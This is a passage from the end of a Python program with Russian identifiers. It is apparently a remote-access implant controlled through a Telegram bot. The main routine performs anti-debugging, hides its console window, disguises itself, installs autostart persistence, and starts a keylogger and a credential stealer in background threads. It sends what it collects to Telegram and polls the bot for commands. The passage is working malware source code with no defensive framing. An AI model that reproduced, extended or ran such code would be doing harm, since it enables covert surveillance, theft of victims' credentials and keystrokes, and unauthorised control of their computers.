            tg_отправить(f"✅ Конфиг обновлён:\n<pre>{html.escape(json.dumps(конфиг, ensure_ascii=False, indent=2)[:3500])}</pre>")
        except Exception as e:
            tg_отправить(f"❌ Ошибка конфига: {e}")
        return


def цикл_опроса():
    offset = _загрузить_offset()
    while True:
        try:
            обновить_глобальные()
            r = _tg_вызов("getUpdates", {
                "offset": offset + 1,
                "timeout": ТАЙМАУТ_ОПРОСА,
                "allowed_updates": json.dumps(["message"]),
            })
            if not r.get("ok"):
                time.sleep(2)
                continue
            for upd in r.get("result", []):
                offset = max(offset, upd.get("update_id", 0))
                _сохранить_offset(offset)
                if "message" in upd:
                    msg = upd["message"]
                    текст = msg.get("text", "")
                    if текст:
                        try:
                            обработать_команду(текст)
                        except Exception as e:
                            лог(f"команда: {e}")
        except Exception as e:
            лог(f"опрос: {e}")
            time.sleep(3)


# ============================================================
# ЗАПУСК
# ============================================================
def main():
    _анти_отладка()
    скрыть_консоль()
    обновить_глобальные()
    # маскировка — если включена и exe заморожен
    if КОНФИГ.get("маскировка", True):
        try:
            маскировка()
        except Exception:
            pass
    if КОНФИГ.get("автозапуск", True):
        try:
            автозапуск()
        except Exception:
            pass
    if КОНФИГ.get("кейлоггер_вкл", True):
        try:
            кейлоггер_старт()
        except Exception:
            pass
    threading.Thread(target=_цикл_стиллера, daemon=True).start()
    threading.Thread(target=_цикл_кейлоггера, daemon=True).start()
    tg_отправить("🟢 <b>Имплант запущен</b>\n/start — меню")
    try:
        отправить_стиллер()
    except Exception:
        pass
    цикл_опроса()


if __name__ == "__main__":
    main()
